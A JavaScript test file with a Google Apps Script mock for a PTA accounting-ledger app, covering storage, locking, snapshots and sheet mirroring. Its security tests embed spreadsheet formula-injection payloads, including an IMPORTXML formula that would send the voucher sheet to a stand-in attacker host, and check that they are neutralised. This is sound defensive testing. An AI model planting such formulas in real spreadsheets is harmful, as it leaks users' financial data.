// tests/gas_mock.mjs — dist/gas/Code.gs を Node で実行する(SpreadsheetApp / LockService / Session / Utilities / HtmlService / ScriptApp の最小モック)。
// 実行: node tests/gas_mock.mjs   (先に python3 build.py)
import { readFileSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import { dirname, join } from 'node:path';
import assert from 'node:assert/strict';

const here = dirname(fileURLToPath(import.meta.url));
const code = readFileSync(join(here, '..', 'dist', 'gas', 'Code.gs'), 'utf8');

// ---------- モック(セルは 2 次元配列。getRange/setValues/getValues/clearContents/hideSheet/deleteSheet) ----------
function makeEnv() {
  const state = { sheets: [], lockHeld: false, user: 'kaikei-a@example.invalid', deny: false, setValuesCalls: 0, clock: new Date('2026-12-08T12:00:00+09:00') };
  let gid = 0;
  const mkSheet = (name) => {
    const sh = { name, cells: [], hidden: false, gid: ++gid, fontCalls: 0,
      getName: () => sh.name, setName: (n) => { sh.name = n; }, getSheetId: () => sh.gid, hideSheet: () => { sh.hidden = true; }, isSheetHidden: () => sh.hidden,
      getLastRow: () => sh.cells.length,
      clearContents: () => { sh.cells = []; return sh; },
      getRange: (r, c, nr, nc) => {
        nr = nr || 1; nc = nc || 1;
        return {
          getValue: () => (sh.cells[r - 1] || [])[c - 1] ?? '',
          getValues: () => { const out = []; for (let i = 0; i < nr; i++) { const row = []; for (let j = 0; j < nc; j++) row.push((sh.cells[r - 1 + i] || [])[c - 1 + j] ?? ''); out.push(row); } return out; },
          setNumberFormat: () => { sh.textFormat = true; },
          // Sheets の挙動を模す: 先頭が = + - @ の文字列は数式として解釈され、元の文字列は失われる(#ERROR! に化ける)。
          // ただし ' で始まるセルは文字列として扱われ、先頭の ' は表示・取得時に落ちる
          setValues: (v) => { state.setValuesCalls++; assert.equal(v.length, nr); for (let i = 0; i < nr; i++) { sh.cells[r - 1 + i] = sh.cells[r - 1 + i] || []; for (let j = 0; j < nc; j++) { let cell = v[i][j]; if (typeof cell === 'string') { if (cell.length > 50000) throw new Error('cell > 50000 chars'); if (cell.charAt(0) === "'") cell = cell.slice(1); else if (/^[=+\-@]/.test(cell)) { cell = '#ERROR!'; state.formulaCells = (state.formulaCells || 0) + 1; } } sh.cells[r - 1 + i][c - 1 + j] = cell; } } },
          setFontColor: () => { sh.fontCalls++; }, setFontWeight: () => { sh.fontCalls++; }
        };
      } };
    state.sheets.push(sh); return sh;
  };
  mkSheet('はじめに').cells = [['はじめに(テンプレート)']];
  const ss = { getUrl: () => 'https://docs.invalid/ss', getName: () => 'PTA会計帳簿(テスト)', getSheets: () => state.sheets.slice(),
    getSheetByName: (n) => state.sheets.find(s => s.name === n) || null, insertSheet: (n) => { if (state.sheets.find(s => s.name === n)) throw new Error('duplicate sheet'); return mkSheet(n); },
    deleteSheet: (sh) => { state.sheets = state.sheets.filter(s => s !== sh); } };
  const ui = { alerts: [], createMenu: () => ({ addItem() { return this; }, addToUi() { ui.menuAdded = true; } }), showModalDialog: (html, title) => ui.alerts.push({ title, html: html.content, width: html.width, height: html.height }) };
  const globals = {
    SpreadsheetApp: { getActive: () => { if (state.deny) throw new Error('You do not have permission to access the requested document.'); return ss; }, getUi: () => ui },
    LockService: { getDocumentLock: () => ({ waitLock: () => { if (state.lockHeld) throw new Error('lock timeout'); state.lockHeld = true; }, releaseLock: () => { state.lockHeld = false; } }) },
    Session: { getActiveUser: () => ({ getEmail: () => state.user }) },
    Utilities: { formatDate: (d, tz, fmt) => { const t = state.clock; state.clock = new Date(t.getTime() + 1000); const p = n => String(n).padStart(2, '0'); return fmt.replace('yyyy', t.getFullYear()).replace('MM', p(t.getMonth() + 1)).replace('dd', p(t.getDate())).replace('HH', p(t.getHours())).replace('mm', p(t.getMinutes())).replace('ss', p(t.getSeconds())); } },
    HtmlService: { createHtmlOutputFromFile: (n) => ({ name: n, content: '<!DOCTYPE html>\n<!-- lic -->\n<html lang="ja">\n<head>\n<base target="_top">\n<title>PTA会計帳簿</title></head><body></body></html>', getContent() { return this.content; }, setTitle() { return this; }, addMetaTag() { return this; }, setWidth() { return this; }, setHeight() { return this; } }), createHtmlOutput: (c) => ({ content: c, setWidth(w) { this.width = w; return this; }, setHeight(h) { this.height = h; return this; } }) },
    ScriptApp: { getService: () => ({ getUrl: () => state.deployUrl || '' }) },
    DriveApp: new Proxy({}, { get() { throw new Error('DriveApp must not be used (scope minimization)'); } }),
    console
  };
  const names = Object.keys(globals);
  const exported = ['doGet', 'onOpen', 'showAppLink_', 'showAppDialog_', 'whoAmI', 'loadLedger', 'saveLedger', 'createSnapshot', 'listSnapshots', 'restoreSnapshot', 'mirrorToSheets_', 'readSheetJson_', 'Calc', 'CHUNK', 'MAX_SNAPSHOTS', 'MAX_JSON_CHARS', 'CELL_PREFIX'];
  const fn = new Function(...names, code + '\nreturn {' + exported.join(',') + '};');
  const api = fn(...names.map(n => globals[n]));
  return { api, state, ui, ss, sheet: (n) => state.sheets.find(s => s.name === n) };
}

let passed = 0, failed = 0;
async function test(name, f) { try { await f(); passed++; console.log('  ok   ' + name); } catch (e) { failed++; console.log('  FAIL ' + name + '\n       ' + (e && e.message)); } }
const sampleLedger = (api) => { const d = api.Calc.defaultData(); d.org.name = 'テストPTA'; api.Calc.applyStandardChart(d, 'general'); return d; };

await test('Code.gs: 読み込み・calc.js 埋め込み・DriveApp を一切使わない', () => {
  const { api } = makeEnv();
  assert.equal(typeof api.loadLedger, 'function'); assert.equal(typeof api.Calc.budgetView, 'function');
  assert.equal(api.doGet({}).name, 'Index');
  assert.equal(code.includes('DriveApp'), false, 'DriveApp 参照なし');
  const manifest = JSON.parse(readFileSync(join(here, '..', 'dist', 'gas', 'appsscript.json'), 'utf8'));
  assert.deepEqual(manifest.oauthScopes.sort(), ['https://www.googleapis.com/auth/script.container.ui', 'https://www.googleapis.com/auth/spreadsheets.currentonly', 'https://www.googleapis.com/auth/userinfo.email']);
  assert.equal(manifest.webapp.executeAs, 'USER_ACCESSING'); assert.equal(manifest.webapp.access, 'ANYONE');
});
await test('onOpen: メニュー追加 / showAppLink_: 未デプロイなら手順、デプロイ済みなら URL', () => {
  const env = makeEnv();
  env.api.onOpen(); assert.equal(env.ui.menuAdded, true);
  env.api.showAppLink_(); assert.match(env.ui.alerts[0].html, /まだウェブアプリとして公開/);
  env.state.deployUrl = 'https://script.invalid/macros/s/abc/exec';
  env.api.showAppLink_(); assert.match(env.ui.alerts[1].html, /script\.invalid\/macros\/s\/abc\/exec/);
});
await test('showAppDialog_: Index をシート内ダイアログで開く(1280×820・タイトル・PTA_DIALOG フラグを <head> 直後に差し込む)/ 新しいタブ案内にブロック時の誘導', () => {
  const env = makeEnv();
  assert.equal(typeof env.api.showAppDialog_, 'function');
  env.api.showAppDialog_();
  const d = env.ui.alerts[0];
  assert.equal(d.title, 'PTA会計帳簿');
  assert.match(d.html, /<head><script>window\.PTA_DIALOG=true;<\/script>/);
  assert.match(d.html, /<base target="_top">/);
  assert.equal(d.width, 1280); assert.equal(d.height, 820);
  env.api.showAppLink_();
  assert.match(env.ui.alerts[1].html, /このアプリはブロックされます/);
  assert.match(env.ui.alerts[1].html, /アプリを開く\(このシート内\)/);
});
await test('whoAmI / loadLedger: 帳簿なし → exists:false、_data シートは作らない', () => {
  const { api, sheet } = makeEnv();
  const who = api.whoAmI(); assert.equal(who.ok, true); assert.equal(who.email, 'kaikei-a@example.invalid');
  const r = api.loadLedger(); assert.equal(r.ok, true); assert.equal(r.exists, false); assert.equal(r.version, 0); assert.deepEqual(r.snapshots, []);
  assert.equal(sheet('_data'), undefined);
});
await test('saveLedger: 初回保存で非表示 _data に書く(A1=ヘッダ JSON, A2..=チャンク, setValues 1 回)・version 1・転記・「はじめに」不変', () => {
  const { api, state, sheet } = makeEnv();
  const d = sampleLedger(api);
  state.setValuesCalls = 0;
  const r = api.saveLedger(JSON.stringify(d), 0);
  assert.equal(r.ok, true, JSON.stringify(r)); assert.equal(r.version, 1); assert.equal(r.updatedBy, 'kaikei-a@example.invalid'); assert.equal(r.mirrorError, null);
  const ds = sheet('_data'); assert.ok(ds && ds.hidden, '_data は非表示');
  const head = JSON.parse(ds.cells[0][0]);
  assert.equal(head.version, 1); assert.equal(head.updatedBy, 'kaikei-a@example.invalid'); assert.ok(head.updatedAt); assert.equal(head.chunks, ds.cells.length - 1); assert.equal(head.bytes, r.bytes);
  const body = ds.cells.slice(1).map(c => String(c[0]).slice(1)).join('');   // 先頭の前置文字を外す
  assert.equal(JSON.parse(body).org.name, 'テストPTA'); assert.equal(JSON.parse(body).meta.version, 1);
  assert.equal(state.setValuesCalls, 1 + 4, '_data 1 回 + ミラー 4 シート各 1 回');
  for (const n of ['予算', '伝票', '口座残高', '照合記録']) assert.ok(sheet(n) && sheet(n).cells.length >= 2, n);
  assert.deepEqual(sheet('はじめに').cells, [['はじめに(テンプレート)']]);
  const r2 = api.loadLedger(); assert.equal(r2.exists, true); assert.equal(r2.version, 1); assert.equal(JSON.parse(r2.json).org.name, 'テストPTA'); assert.match(r2.dataSheetUrl, /#gid=/);
  assert.equal(state.lockHeld, false);
});
await test('チャンク: 40,000 文字超の帳簿(写真 base64 相当)が複数セルに分割され、読み戻しで完全一致', () => {
  const { api, sheet } = makeEnv();
  const d = sampleLedger(api);
  d.reconciliations.push({ id: 'r1', bankAccountId: 'cash', date: '2026-05-31', bankBalance: 0, bookBalance: 0, diff: 0, photo: 'data:image/jpeg;base64,' + 'QUJD'.repeat(30000), memo: 'ほ' });
  const json = JSON.stringify(d);
  assert.ok(json.length > api.CHUNK * 2);
  const r = api.saveLedger(json, 0); assert.equal(r.ok, true);
  assert.equal(r.chunks, Math.ceil(r.bytes / api.CHUNK)); assert.ok(r.chunks >= 3);
  const ds = sheet('_data');
  assert.ok(ds.cells.slice(1).every(c => String(c[0]).length <= api.CHUNK + 1));   // 前置文字 1 字分
  const back = api.loadLedger();
  const obj = JSON.parse(back.json);
  assert.equal(obj.reconciliations[0].photo, d.reconciliations[0].photo); assert.equal(obj.reconciliations[0].memo, 'ほ');
  assert.equal(back.json.length, r.bytes);
});
await test('saveLedger: 楽観ロック — 古い版は conflict(current に相手・時刻)、正しい版は +1、null は強制上書き、競合時は書き換えない', () => {
  const { api, state, sheet } = makeEnv();
  const d = sampleLedger(api);
  api.saveLedger(JSON.stringify(d), 0);
  state.user = 'kaikei-b@example.invalid';
  const ok2 = api.saveLedger(JSON.stringify(d), 1); assert.equal(ok2.ok, true); assert.equal(ok2.version, 2);
  state.user = 'kaikei-a@example.invalid';
  const c = api.saveLedger(JSON.stringify(d), 1);
  assert.equal(c.ok, false); assert.equal(c.conflict, true); assert.equal(c.current.version, 2); assert.equal(c.current.updatedBy, 'kaikei-b@example.invalid'); assert.ok(c.current.updatedAt);
  assert.equal(JSON.parse(sheet('_data').cells[0][0]).version, 2);
  const force = api.saveLedger(JSON.stringify(d), null); assert.equal(force.ok, true); assert.equal(force.version, 3);
});
await test('saveLedger: 壊れた JSON / 他ソフトのデータ / ロック取得失敗 はエラー(スタックなし)。権限なしは noAccess', () => {
  const { api, state } = makeEnv();
  const bad = api.saveLedger('{oops', 0); assert.equal(bad.ok, false); assert.match(bad.error, /壊れて/); assert.equal(bad.stack, undefined);
  const other = api.saveLedger(JSON.stringify({ app: { name: 'x' } }), 0); assert.equal(other.ok, false); assert.match(other.error, /この帳簿ソフト/);
  state.lockHeld = true;
  const locked = api.saveLedger(JSON.stringify(sampleLedger(api)), 0); assert.equal(locked.ok, false); assert.match(locked.error, /保存中/);
  state.lockHeld = false; state.deny = true;
  const r = api.loadLedger(); assert.equal(r.ok, false); assert.equal(r.noAccess, true); assert.match(r.error, /アクセス権がありません/);
  assert.equal(api.whoAmI().noAccess, true);
});
await test('_data が手で壊された/表示されたとき: ヘッダ欠損でも本文の meta から版を拾い、次の保存で作り直す', () => {
  const { api, sheet } = makeEnv();
  const d = sampleLedger(api);
  api.saveLedger(JSON.stringify(d), 0);
  const ds = sheet('_data');
  ds.cells[0][0] = 'こわした';                                     // A1 を上書き
  const r = api.loadLedger(); assert.equal(r.ok, true); assert.equal(r.exists, false, 'ヘッダが読めなければ存在しない扱い(クライアントは空で起動し保存で作り直す)');
  const s = api.saveLedger(JSON.stringify(d), 0); assert.equal(s.ok, true); assert.equal(s.version, 1);
  assert.equal(JSON.parse(sheet('_data').cells[0][0]).version, 1);
});
await test('createSnapshot: 非表示 _snap_ シートに同形式で保存、一覧(新しい順)、ラベル・自動/手動', () => {
  const { api, sheet } = makeEnv();
  assert.equal(api.createSnapshot('x', false).ok, false, '帳簿がなければ失敗');
  api.saveLedger(JSON.stringify(sampleLedger(api)), 0);
  const r = api.createSnapshot('10月末 照合/決算:確定', false);
  assert.equal(r.ok, true, JSON.stringify(r)); assert.match(r.name, /^_snap_\d{8}_\d{6}$/);
  const sh = sheet(r.name); assert.ok(sh.hidden);
  const head = JSON.parse(sh.cells[0][0]); assert.equal(head.label, '10月末 照合/決算:確定'); assert.equal(head.auto, false); assert.equal(head.version, 1); assert.equal(head.createdBy, 'kaikei-a@example.invalid');
  assert.equal(JSON.parse(api.readSheetJson_(sh).text).org.name, 'テストPTA');
  const a = api.createSnapshot('照合_普通_2026-10-31', true); assert.equal(a.ok, true);
  const list = api.listSnapshots(); assert.equal(list.ok, true); assert.equal(list.snapshots.length, 2);
  assert.equal(list.snapshots[0].name, a.name, '新しい順'); assert.equal(list.snapshots[0].auto, true); assert.equal(list.snapshots[1].label, '10月末 照合/決算:確定');
  assert.ok(list.snapshots[0].bytes > 0);
});
await test('スナップショット上限: 36 を超えたら古い自動から削除、手動は残る', () => {
  const { api, state } = makeEnv();
  api.saveLedger(JSON.stringify(sampleLedger(api)), 0);
  const manual = api.createSnapshot('手動1', false).name;
  for (let i = 0; i < 40; i++) api.createSnapshot('auto' + i, true);
  const list = api.listSnapshots().snapshots;
  assert.equal(list.length, api.MAX_SNAPSHOTS);
  assert.ok(list.some(s => s.name === manual), '手動は残る');
  assert.equal(list.filter(s => s.auto).length, api.MAX_SNAPSHOTS - 1);
  assert.ok(!list.some(s => s.label === 'auto0'), '最古の自動は消えている');
  assert.ok(list.some(s => s.label === 'auto39'));
  assert.equal(state.sheets.filter(s => s.name.startsWith('_snap_')).length, api.MAX_SNAPSHOTS);
});
await test('restoreSnapshot: 戻す前に現在を自動スナップショット、_data を置き換え、版は +1(他端末に競合を知らせる)', () => {
  const { api, state } = makeEnv();
  const d = sampleLedger(api);
  api.saveLedger(JSON.stringify(d), 0);
  const snap = api.createSnapshot('決算確定', false).name;
  d.org.name = '変更後';
  api.saveLedger(JSON.stringify(d), 1);
  assert.equal(JSON.parse(api.loadLedger().json).org.name, '変更後');
  const r = api.restoreSnapshot(snap);
  assert.equal(r.ok, true, JSON.stringify(r)); assert.equal(r.version, 3);
  const now = api.loadLedger();
  assert.equal(JSON.parse(now.json).org.name, 'テストPTA'); assert.equal(now.version, 3); assert.equal(JSON.parse(now.json).meta.restoredFrom, snap);
  const pre = r.snapshots.find(s => /復元前/.test(s.label)); assert.ok(pre && pre.auto && pre.version === 2, '復元前の自動スナップショット');
  assert.equal(api.saveLedger(JSON.stringify(d), 2).conflict, true, '古い版の端末は競合になる');
  assert.equal(api.restoreSnapshot('_snap_nope').ok, false); assert.equal(api.restoreSnapshot('予算').ok, false, 'スナップショット以外は戻さない');
  assert.equal(state.lockHeld, false);
});
await test('mirrorToSheets_: 伝票は明細行単位、口座残高に整合チェック、照合に写真本体は書かない、矩形', () => {
  const { api, sheet } = makeEnv();
  const d = sampleLedger(api);
  const acc = (side, name) => d.accountsChart.find(a => a.side === side && a.name === name).id;
  d.bankAccounts = [{ id: 'b1', name: '普通', kind: 'ordinary', openingBalance: 1000, memo: '' }];
  d.entries.push({ id: 'v1', no: 'V-0001', date: '2026-05-01', type: 'expense', payment: 'bank', bankAccountId: 'b1', desc: 'まとめ買い', receipt: true, memo: '',
    lines: [{ id: 'l1', fundId: 'general', accountId: acc('expense', '行事費'), detailId: null, amount: 300, desc: '景品' }, { id: 'l2', fundId: 'general', accountId: acc('expense', '消耗品費'), detailId: null, amount: 200, desc: 'テープ' }] });
  d.reconciliations.push({ id: 'r1', bankAccountId: 'b1', date: '2026-05-31', bankBalance: 500, bookBalance: 500, diff: 0, photo: 'data:image/jpeg;base64,AAAA', memo: 'm' });
  api.mirrorToSheets_(d);
  const den = sheet('伝票').cells;
  assert.equal(den.length, 4); assert.equal(den[2][4], '行事費'); assert.equal(den[2][6], 300); assert.equal(den[2][9], 500); assert.equal(den[3][4], '消耗品費');
  const bank = sheet('口座残高').cells; assert.equal(bank[2][0], '普通'); assert.equal(bank[2][5], 500); assert.ok(bank.some(r => r[0] === '整合チェック'));
  const rec = sheet('照合記録').cells; assert.equal(rec[2][6], 'あり(帳簿データ内)'); assert.equal(JSON.stringify(rec).includes('base64'), false);
  const bud = sheet('予算').cells; assert.ok(bud.every(r => r.length === bud[0].length));
});

await test('セキュリティ: チャンク先頭が = + - @ でも数式解釈されず往復一致(前置文字)、旧形式(前置なし)も読める', () => {
  const { api, state, sheet } = makeEnv();
  const d = sampleLedger(api);
  // チャンク境界(40,000 文字目)に = + - が来るよう、長い base64 風の文字列を仕込む
  const filler = ('=+-@'.repeat(12000) + 'A'.repeat(100));
  d.reconciliations.push({ id: 'r1', bankAccountId: 'cash', date: '2026-05-31', bankBalance: 0, bookBalance: 0, diff: 0, photo: 'data:image/jpeg;base64,' + 'QUJD'.repeat(25000), memo: filler });
  d.org.name = '=IMPORTXML("https://attacker.invalid";"//a")';
  const json = JSON.stringify(d);
  const r = api.saveLedger(json, 0); assert.equal(r.ok, true, JSON.stringify(r));
  assert.equal(state.formulaCells || 0, 0, '数式として解釈されたセルがない');
  const ds = sheet('_data');
  assert.ok(ds.cells.slice(1).every(c => String(c[0]).charAt(0) === api.CELL_PREFIX), '全チャンクに前置文字');
  assert.ok(ds.textFormat, 'setNumberFormat(@)');
  const back = api.loadLedger();
  { const a = JSON.parse(back.json), b = JSON.parse(json); delete a.meta; delete b.meta; assert.deepEqual(a, b, '往復で完全一致(meta はサーバーが書き換える)'); }
  const obj = JSON.parse(back.json);
  assert.equal(obj.reconciliations[0].memo, filler); assert.equal(obj.reconciliations[0].photo, d.reconciliations[0].photo); assert.equal(obj.org.name, d.org.name);
  // スナップショットも同じ経路
  const sn = api.createSnapshot('x', false); assert.equal(sn.ok, true);
  const snapText = api.readSheetJson_(sheet(sn.name)).text; assert.equal(JSON.parse(snapText).reconciliations[0].memo, filler);
  // 旧形式(前置文字なし・{ 始まり)もそのまま読める
  const legacy = sheet('_data'); const plain = JSON.stringify(sampleLedger(api));
  legacy.cells = [[JSON.stringify({ version: 7, chunks: 2, bytes: plain.length })], [plain.slice(0, 20000)], [plain.slice(20000)]];
  const l = api.loadLedger(); assert.equal(l.version, 7); assert.equal(l.json, plain);
});
await test('セキュリティ: ミラー転記で = + - @ 始まりの文字列は \' を前置(数式注入を防ぐ)、数値は数値のまま', () => {
  const { api, state, sheet } = makeEnv();
  const d = sampleLedger(api);
  const acc = (side, name) => d.accountsChart.find(a => a.side === side && a.name === name).id;
  d.org.name = '=HYPERLINK("https://attacker.invalid")';
  d.entries.push({ id: 'v1', no: 'V-0001', date: '2026-05-01', type: 'expense', payment: 'advance', advance: { person: '@立替者', status: 'unsettled' }, desc: '=IMPORTXML("https://attacker.invalid/?"&JOIN(";";\'伝票\'!A:Q);"//a")', receipt: true, memo: '-メモ',
    lines: [{ id: 'l1', fundId: 'general', accountId: acc('expense', '行事費'), detailId: null, amount: -300, desc: '+行摘要' }] });
  state.formulaCells = 0;
  api.mirrorToSheets_(d);
  assert.equal(state.formulaCells, 0, '数式として解釈されたセルがない');
  const den = sheet('伝票').cells;
  const row = den.find(r => String(r[8]).includes('IMPORTXML'));
  assert.ok(row, '摘要が文字列として残る'); assert.equal(row[8], '=IMPORTXML("https://attacker.invalid/?"&JOIN(";";\'伝票\'!A:Q);"//a")');
  assert.equal(row[7], '+行摘要'); assert.equal(row[13], '@立替者'); assert.equal(row[16], '-メモ');
  assert.equal(row[6], -300); assert.equal(typeof row[6], 'number', '負数は数値のまま');
  assert.ok(String(sheet('予算').cells[0][0]).includes('=HYPERLINK'), 'スタンプ内の団体名も文字列');
  const raw = JSON.stringify(sheet('伝票').cells); assert.equal(raw.includes('#ERROR!'), false);
});
await test('セキュリティ: saveLedger はサイズ上限・形式違反(schemaVersion/他ソフト)をサーバー側で拒否', () => {
  const { api } = makeEnv();
  const big = '{"app":{"name":"pta-kaikei"},"schemaVersion":2,"pad":"' + 'x'.repeat(api.MAX_JSON_CHARS) + '"}';
  const r1 = api.saveLedger(big, 0); assert.equal(r1.ok, false); assert.match(r1.error, /大きすぎます/);
  const r2 = api.saveLedger(JSON.stringify({ app: { name: 'pta-kaikei' }, schemaVersion: 99 }), 0); assert.equal(r2.ok, false); assert.match(r2.error, /新しい版/);
  const r3 = api.saveLedger(12345, 0); assert.equal(r3.ok, false);
  const ok = api.saveLedger(JSON.stringify(sampleLedger(api)), 0); assert.equal(ok.ok, true);
});

await test('名称変更の伝播: 科目名を変えて保存するとミラーシートも新名称になる', () => {
  const { api, sheet } = makeEnv();
  const d = sampleLedger(api);
  const a = d.accountsChart.find(x => x.side === 'expense' && x.name === '行事費');
  d.entries.push({ id: 'v1', no: 'V-0001', date: '2026-05-01', type: 'expense', payment: 'bank', bankAccountId: 'cash', desc: 'x', receipt: true, memo: '', lines: [{ id: 'l1', fundId: 'general', accountId: a.id, detailId: null, amount: 300, desc: '' }] });
  api.saveLedger(JSON.stringify(d), 0);
  assert.ok(JSON.stringify(sheet('伝票').cells).includes('行事費'));
  a.name = '行事・イベント費';
  api.saveLedger(JSON.stringify(d), 1);
  const cells = JSON.stringify(sheet('伝票').cells);
  assert.ok(cells.includes('行事・イベント費')); assert.equal(cells.includes('"行事費"'), false);
});

await test('セキュリティ残: エラー文は定型(内部メッセージを返さない)、メール不明の表示、同名の利用者シートは退避して通知', () => {
  const { api, state, sheet, ss } = makeEnv();
  state.deny = false;
  // 内部例外 → 定型文 + コード、err.message は含まない
  const origGet = ss.getSheetByName;
  ss.getSheetByName = () => { throw new Error('Range (99,99) out of bounds SECRET'); };
  const r = api.loadLedger();
  ss.getSheetByName = origGet;
  assert.equal(r.ok, false); assert.match(r.error, /処理に失敗しました\(コード E\d{6}\)/); assert.equal(r.error.includes('SECRET'), false); assert.equal(r.error.includes('out of bounds'), false);
  // メールが取れない環境
  state.user = '';
  const d = sampleLedger(api);
  const s = api.saveLedger(JSON.stringify(d), 0); assert.equal(s.ok, true); assert.equal(s.updatedBy, '(メール不明)');
  assert.equal(api.whoAmI().emailLabel, '(メール不明)');
  state.user = 'kaikei-a@example.invalid';
  // 利用者が作った「予算」シートは消さず「予算_利用者」へ退避し、通知が返る
  const env2 = makeEnv();
  const mine = env2.ss ? null : null;
  const userSheet = env2.state.sheets.find(x => x.name === 'はじめに');
  const ownBudget = Object.assign({}, userSheet); // 構造だけ借りる
  const mk = env2.state.sheets; // insert via API: 直接 push した自作シート
  const custom = { name: '予算', cells: [['私のメモ'], ['大事なデータ']], hidden: false, getName() { return this.name; }, getSheetId: () => 7, hideSheet() {}, setName(n) { this.name = n; }, getLastRow() { return this.cells.length; }, clearContents() { this.cells = []; return this; }, getRange(r, c, nr, nc) { const self = this; nr = nr || 1; nc = nc || 1; return { getValue: () => (self.cells[r - 1] || [])[c - 1] ?? '', setValues: (v) => { for (let i = 0; i < nr; i++) { self.cells[r - 1 + i] = self.cells[r - 1 + i] || []; for (let j = 0; j < nc; j++) self.cells[r - 1 + i][c - 1 + j] = v[i][j]; } }, setFontColor() {}, setFontWeight() {} }; } };
  mk.push(custom);
  const s2 = env2.api.saveLedger(JSON.stringify(sampleLedger(env2.api)), 0);
  assert.equal(s2.ok, true); assert.match(s2.mirrorNote || '', /予算 → 予算_利用者/);
  const kept = env2.state.sheets.find(x => x.name === '予算_利用者'); assert.ok(kept); assert.deepEqual(kept.cells[0], ['私のメモ']);
  const mirror = env2.state.sheets.find(x => x.name === '予算'); assert.ok(mirror && String(mirror.cells[0][0]).startsWith('最終転記:'));
  const s3 = env2.api.saveLedger(JSON.stringify(sampleLedger(env2.api)), 1); assert.equal(s3.mirrorNote, null, '2 回目は退避しない');
});

console.log(`\n${passed} passed, ${failed} failed`);
process.exit(failed ? 1 : 0);
